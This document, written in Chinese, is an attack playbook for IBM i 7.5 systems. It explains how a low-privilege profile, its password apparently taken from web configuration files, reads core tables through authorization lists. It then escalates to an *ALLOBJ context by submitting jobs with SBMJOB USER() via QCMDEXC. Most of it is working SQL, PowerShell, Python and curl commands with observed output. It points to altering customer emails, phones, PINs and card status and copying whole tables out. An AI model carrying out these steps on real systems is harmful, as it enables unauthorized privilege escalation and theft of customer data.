# IBM i 7.5：低权 profile 借授权列表读核心表 + SBMJOB USER() 提权到 *ALLOBJ

适用：IBM i (OS/400) 7.x，DRDA 监听 446，可通过 ODBC（IBM i Access / pyodbc-ibm_db）直连；
    或已控一台装了 IBM i Access ODBC 驱动、注册了 DSN 的 Windows 主机。
价值：从"一个中间层服务账号"直接到"全系统 *ALLOBJ 上下文"（等价 root），并可读走业务库核心表。

## 0. 前置条件

- 一个可登录的 IBM i profile（`STATUS=*ENABLED`，未 lock）。口令常来自同网段 Web 站点的明文配置。
- 连接方式二选一：
  a) 直连 DRDA：`Server=<host or system name>;Port=446;Database=<lib>;Uid=<user>;Pwd=<pwd>;`
     （pyodbc 需 IBM i Access ODBC 驱动；Linux 上 `ibm_db` 亦可）
  b) 借一台已装的 Windows 主机用现成 DSN：`DSN=<dsn>;Uid=<user>;Pwd=<pwd>;`
- 前提判据（决定走哪条路）：
  - 能直连 → 后续全部可用。
  - 只能经 MSSQL 链接服务器 / 网站连接池 → `SELECT CURRENT_USER` 会固定返回网站标识（如 USERWEB），
    **所有权限判定都是错的**，必须先想办法拿到原生 DRDA 会话。

## 1. 建立会话并确认身份（第一步永远是这一步）

```powershell
$c = New-Object System.Data.Odbc.OdbcConnection('DSN=<dsn>;Uid=<user>;Pwd=<pwd>;')
$c.Open()
$cmd = $c.CreateCommand()
$cmd.CommandText = 'SELECT CURRENT_USER FROM SYSIBM.SYSDUMMY1'
$cmd.ExecuteScalar()
# 期望回显：<user>（不是你借道的那台应用服务器/链接服务器的身份）
```

Python 等价（Linux 直连）：

```python
import pyodbc
cn = pyodbc.connect("DRIVER={IBM i Access ODBC Driver};SYSTEM=<host>;PORT=446;"
                    "DATABASE=<lib>;UID=<user>;PWD=<pwd>;", autocommit=True)
print(cn.cursor().execute("SELECT CURRENT_USER FROM SYSIBM.SYSDUMMY1").fetchval())
```

同时确认服务端版本（决定 QSYS2 视图是否齐全）：`SELECT OS_VERSION, OS_RELEASE FROM SYSIBM.SYSDUMMY1`，
或读连接对象的 `ServerVersion`（7.5 实测为 `07.05.0015`）。

## 2. 判 profile 真实权限面

```sql
SELECT USER_NAME, USER_CLASS_NAME, SPECIAL_AUTHORITIES, GROUP_PROFILE_NAME,
       STATUS, PREVIOUS_SIGNON, TEXT_DESCRIPTION
FROM QSYS2.USER_INFO WHERE USER_NAME='<user>';
```

典型命中（实测）：

```
USER_CLASS_NAME     = *SECOFR
SPECIAL_AUTHORITIES = *SECADM *JOBCTL *SPLCTL *AUDIT *IOSYSCFG
GROUP_PROFILE_NAME  = <主组>
STATUS              = *ENABLED
```

**关键判读**：
- `SPECIAL_AUTHORITIES` 里 **没有 *ALLOBJ 不等于没权限** —— 权限可能全来自组/AUTL（见步骤 3）。
- `*SPLCTL` 本身就足够执行 `QSYS2.QCMDEXC`，这是提权的开关。
- 直接授权往往很少：`SELECT * FROM QSYS2.OBJECT_PRIVILEGES WHERE GRANTEE='<user>'`，
  实测只命中 3 张历史测试表 —— 别因为这里"几乎是空的"就判死。

## 3. 解释"为什么能读核心表"：组 + 授权列表

```sql
-- 该 profile 的主组在某个 AUTL 上是什么权限
SELECT * FROM QSYS2.AUTHORIZATION_LIST_USER_INFO WHERE AUTHORIZATION_LIST='<AUTL名>';

-- 目标对象到底把权限给了谁
SELECT * FROM QSYS2.OBJECT_PRIVILEGES
WHERE SYSTEM_OBJECT_SCHEMA='<库>' AND SYSTEM_OBJECT_NAME='<表>';
```

实测形态：

```
<库> <表>  *PUBLIC  *AUTL  AUTHORIZATION_LIST=<AUTL名>
<库> <表>  <主组>   *ALL
<库> <表>  *PUBLIC  *EXCLUDE
```

即：对象对 *PUBLIC 只给 *AUTL，而调用者的主组在该 AUTL 上是 *ALL → 会话天然拥有
含 `DATA_READ/DATA_UPDATE/DATA_ADD/DATA_DELETE` 的全部权限。

批量筛"哪些表能被本会话直接改"（比逐表查快）：

```sql
SELECT TABLE_SCHEMA, TABLE_NAME, PRIVILEGE_TYPE
FROM QSYS2.TABLE_PRIVILEGES
WHERE GRANTEE='PUBLIC' AND PRIVILEGE_TYPE <> 'SELECT'
ORDER BY 1,2;
-- 若返回 INSERT/UPDATE/DELETE/ALTER/INDEX 一堆，说明业务表对所有人可写，
-- 这条不靠提权就能改数据；提权的额外收益是读 *EXCLUDE 的库与把数据搬走。
```

读回验证（先读基线，改完再读，注意保留原值便于还原）：

```sql
SELECT <键字段>, <邮箱/电话字段> FROM <库>.<表> WHERE <键字段> IN (...) FETCH FIRST 20 ROWS ONLY;
```

## 4. 提权：把命令作业提交成 *ALLOBJ 档案执行

核心就一句：**`SBMJOB ... USER(<目标档案>)`**，通过 `QSYS2.QCMDEXC` 调用。

```sql
-- 4.1 最小验证：把调用者读不到的只读表 CPYF 成自己的物理文件
CALL QSYS2.QCMDEXC('SBMJOB CMD(CPYF FROMFILE(<只读库>/<只读表>) TOFILE(<落点库>/ZZPROBE) CRTFILE(*YES) MBROPT(*REPLACE)) JOB(ZZPROBE) USER(<ALLOBJ档案>) JOBQ(QSYS/QCTL)');

-- 4.2 第二条验证：DSPOBJD 输出到表（附带拿到对象清单与属性）
CALL QSYS2.QCMDEXC('SBMJOB CMD(DSPOBJD OBJ(<库>/*ALL) OBJTYPE(*FILE) OUTPUT(*OUTFILE) OUTFILE(<落点库>/ZZOB) OUTMBR(*FIRST *REPLACE)) JOB(ZZOB) USER(<ALLOBJ档案>) JOBQ(QSYS/QCTL)');
```

注意事项：
- **`QCMDEXC` 返回 rows=0 是正常的**（CALL 无结果集），不要据此判失败。
- 作业是异步的；提交后 sleep 1~3s 再查，或轮询 `QSYS2.SYSTABLES`。
- 命令串写在单引号里，内部单引号需转义；命令长度超过 ~5000 时改用 QCMDEXC 的 length 参数或写 CL 源。
- 想直接看命令输出：`OUTPUT(*PRINT)` 生成假脱机文件，再用 `QSYS2.SPOOLED_FILE_INFO` 或 FTP 取。

## 5. 判据：作业是否真的换了身份（必须三条都满足）

```sql
SELECT TABLE_SCHEMA, TABLE_NAME, TABLE_OWNER, COLUMN_COUNT, ROW_LENGTH
FROM QSYS2.SYSTABLES
WHERE TABLE_SCHEMA='<落点库>' AND TABLE_NAME LIKE 'ZZ%';
```

实测回显：

```
<落点库>|ZZPROBE|TORRESM |69 |1856     -- 69 列 = DSPUSRPRF QADUPPRF 输出格式
<落点库>|ZZOB   |TORRESM |116|726
```

- a) `TABLE_OWNER` = **提交时指定的 USER 档案名**（不是调用者）→ 作业确实换了身份；
- b) 列数/行宽等于预期输出格式 → 命令真的执行了，不是"提交成功但被拒"；
- c) 同一源对象用调用者身份 SELECT 报 `SQL0551` → 权限是借来的，不是本来就有。

反证（同一连接立即执行）：

```sql
SELECT * FROM <原本无权的库>.<表> FETCH FIRST 5 ROWS ONLY;
-- ERROR [42S02/42000] SQL0551 - No tiene autorización para el objeto ... tipo *FILE
```

## 6. 提交矩阵与失败原因（实测）

| USER 档案类型 | 结果 |
|---|---|
| 普通 / 服务账号 / 中间层账号 / 普通 *ALLOBJ 业务档 | `OK rows=0`（作业正常跑） |
| `QSYS` / `QSECOFR` | `CPF0006` |
| `QCPMGTDIR` | `CPF1338` |

- CPF0006 / CPF1338 = **不允许把作业提交到 IBM 系统级档案**，不是权限判定失败；
  换任意一个普通 *ALLOBJ 业务档案即可，没必要死磕 QSECOFR。
- `SQL0551` / `SQL0552`：调用者连 QCMDEXC 都没权限，或没有 *SPLCTL，先回步骤 2。
- 提交成功但目标表始终不出现：JOBQ（QCTL）不可用、作业被 HLDJOB、落点库对目标档案不可写。
  排查：`SELECT * FROM QSYS2.OUTPUT_QUEUE_ENTRIES`，或 `DSPLOG`，作业日志里会有具体 CPF 码。

## 7. 顺手可捡的横向面

- **FTP（21/tcp）验活**（判断档案是否可用，比反复试 SQL 快）：
  ```bash
  curl -v "ftp://<user>:<pwd>@<host>/QSYS.LIB/"     # 期望 331 → 230 <user> logged on → 250 列目录
  ```
  230 + 250 说明档案 `*ENABLED` 且未 lock，同时 FTP 本身也是可取 IFS/QSYS 文件的通道。
- **`*PUBLIC` 可写**（本例实测存在）：若 `QSYS2.TABLE_PRIVILEGES` 显示核心表对 PUBLIC 给
  INSERT/UPDATE/DELETE，则**不提权也能改**客户邮箱/电话/PIN/卡状态；提权的价值在于
  读 *EXCLUDE 表和用 `CPYF` 把整表搬到可下载的落点库。
- 写操作前先读基线原值并记录，验证完立即还原；非 journal 的表自动提交即持久，**无法回滚**。